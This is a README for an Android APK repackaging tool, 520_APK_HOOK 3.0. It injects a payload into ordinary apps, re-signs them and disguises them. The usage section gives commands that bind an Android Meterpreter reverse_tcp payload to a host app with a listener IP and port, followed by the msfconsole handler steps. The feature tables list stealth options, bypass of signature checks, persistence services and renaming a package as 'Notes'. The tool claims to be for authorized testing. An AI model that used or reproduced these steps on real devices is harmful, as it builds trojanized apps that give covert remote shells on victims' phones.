# 520_APK_HOOK 3.0

[中文说明](Readme.md) · [Update log](CHANGELOG.md)

Take an ordinary Android APK, make the shell load your payload, re-sign it, and
hand you a package that installs and runs on Android 5.0 – 17.

> **Original author:** BaoGuo ([cleverbao/520apkhook](https://github.com/cleverbao/520apkhook)).
> 2.x / 3.0 maintained by **huocai250** <1332334007@qq.com>. Apache-2.0.
>
> For authorized testing and learning only. You are responsible for what you do
> with the artifacts.

---

## 1. What it is

`520ApkHook` repacks an APK so that **your** dex runs first instead of the host
app's `Application`. Six modes trade off "how much of the host we rewrite"
against "how modern a device we can run on".

Everything is a single Python entry point — `python main.py …`. The 3.0 GUI
(`--gui`) is only a thin shell around the exact same command line.

### 1.1 What 3.0 adds over 2.0

| Area | 3.0 |
|---|---|
| Hidden API | Shell no longer depends on a single trick: `direct` (API<29) → `unsafe` (`VMRuntime.setHiddenApiExemptions`) → `inmemory` → on-disk `DexClassLoader`. `--hiddenapi auto\|direct\|unsafe\|inmemory\|off` |
| Signature checks | Static scan of the host (`utils/SigScan.py`) plus an injected runtime rewrite (`utils/SigHook.py`), applied **before** the host's `Application.onCreate()` |
| Split packages | `.apks` / XAPK / AAB-style input: base + `config.*` merged, or re-split by ABI/density with an `install-multiple` script (`--split abi\|density`) |
| Low `minSdk` + mode 6 | Payload stays encrypted and is decrypted to a disk dex instead of falling back to plaintext |
| Signing | `--cert-profile random\|play\|self\|legacy` — per-build keystore, deterministic with `--seed` |
| Keep-alive | `--keepalive full`: foreground service + watchdog process + `JobScheduler` + `AlarmManager` + boot receiver |
| Stealth | `--stealth`: randomized entry class / assets dir / log name / tag, `debuggable` off, notifications use the real app label |
| Ops | `--doctor` (install → launch → logcat → advice), `--batch DIR`, `--json` |
| Delivery | Optional PySide6 GUI, Nuitka one-file build, Docker image, GitHub Actions CI |

---

## 2. Requirements

* Python **3.8+** (3.9–3.12 in CI)
* A JRE (17 tested) — provided by `libs/`, or `--java PATH`
* `rich`, `pycryptodome` (`python install.py` / `pip install -r requirements.txt`)
* Optional: `PySide6` for `--gui`

```bash
python install.py            # checks everything, installs what is missing
python install.py --check    # only check
```

---

## 3. Usage

```bash
# Most common: no host dex rewrite + encrypted payload (Android 8+).
python main.py -n app.apk -m 6 --lhost 192.0.2.10 --lport 4444

# Start the handler (msfconsole):
#   use exploit/multi/handler
#   set PAYLOAD android/meterpreter/reverse_tcp
#   set LHOST 192.0.2.10
#   set LPORT 4444
#   set ExitOnSession false
#   exploit -j
```

Other everyday invocations:

```bash
python main.py -n app.apk --analyze                 # report only, exit 2 on problems
python main.py -n app.apk -m 6 --dry-run            # plan only, no APK
python main.py -n app.apk -m 1 --lhost 1.2.3.4 --lport 4444 \
       --rename-package com.example.skin --label "Notes"
python main.py -n app.apk -m 6 --keepalive full --stealth --cert-profile random \
       --split abi --lhost 1.2.3.4 --lport 4444
python main.py --doctor -n out.apk                  # install + launch + logcat
python main.py --batch ./apks -m 6 --lhost 1.2.3.4 --lport 4444
python main.py -n app.apk -m 6 --json --lhost 1.2.3.4 --lport 4444
```

`--json` prints one machine-readable line at the end; `--batch` writes
`batch-report.json`; both are meant for scripts and CI.

---

## 4. The six modes

| Mode | What it does | Android | Rewrites host dex | Payload |
|---|---|---|---|---|
| 1 | Re-shell + payload + keep-alive | 5.0 – 17 | yes (ciphertext in assets) | encrypted |
| 2 | Payload only, keep host `Application` | 5.0 – 17 | yes | plaintext |
| 3 | Re-shell only, no payload | 5.0 – 17 | yes (ciphertext) | — |
| 4 | Rebuild only (alignment / signing) | 5.0 – 17 | no | — |
| 5 | Zero-dex-edit injection via provider | 5.0 – 17 | no (new dex) | plaintext |
| 6 | Zero-dex-edit + encrypted payload | 8.0 – 17 | no (new dex) | encrypted |

Rule of thumb: **start with 6**; drop to 5 if the payload cannot be decrypted on
the device; use 1/3 only when you must replace the host `Application`.

`python main.py --mode-help` prints the per-mode contract (needs `--lport`?
works on which Android? what to do when it fails?).

---

## 5. Self-tests (no device needed)

```bash
python main.py --analyze -n out.apk                 # artifact inspection
python main.py --align -n out.apk                   # 16 KB page alignment only
python tests/test_e2e.py                            # 5 fixtures × 5 modes + 2.0/3.0 extras
python tools/build_shell.py                         # rebuild shell dex from smali
```

The e2e suite is the release gate: it builds real packages from synthetic
fixtures, then decodes the manifest, re-reads every dex and checks
alignment/plaintext-encrypted invariants. A red case blocks the tag.

---

## 6. Directory layout

```
main.py                 thin CLI shim
apkhook/                pipeline, CLI, texts, features (stealth/hiddenapi/keepalive/…), gui
utils/                  APK/zip/AXML/ELF/signing/msf/sigscan/sighook/splits/keystore/doctor
libs/                   jars, keystores, shell dex sources, msf stage
tools/                  build_shell.py, build_exe.py, fakes for tests
tests/                  e2e suite + fixture builder
.github/workflows/ci.yml
WorkDir/                scratch space (per run, ignored by git)
```

---

## 7. FAQ

**"App installs but closes immediately."** Almost always a dex that ART tries to
open as plaintext. Mode 1/3 keep ciphertext under `assets/apkhook/dex/*.bin`;
check `WorkDir/report.json → verify.dexes[].plaintext`.

**"Installs on Android 11+ but not on 15."** 16 KB page alignment. `--page-align`
is on by default; `python main.py --align -n out.apk` verifies it.

**"Session connects then drops."** Foreground service was killed. Use mode 1 and
`--keepalive full`, and allow the app to run in background / ignore battery
optimization.

**"Signature check fails at runtime."** Add `--sig-bypass`; it scans first and
reports sites in `report.json → sigscan`.

---

## 8. Credits & license

* Original project: [cleverbao/520apkhook](https://github.com/cleverbao/520apkhook) by BaoGuo.
* Maintenance, 2.0 rewrite and 3.0 features: huocai250.
* Apache-2.0 — see [LICENSE](LICENSE).

## 9. Disclaimer

Provided for authorized security testing, malware analysis training and
research. Do not use it on devices or applications you do not own or have
written permission to test.
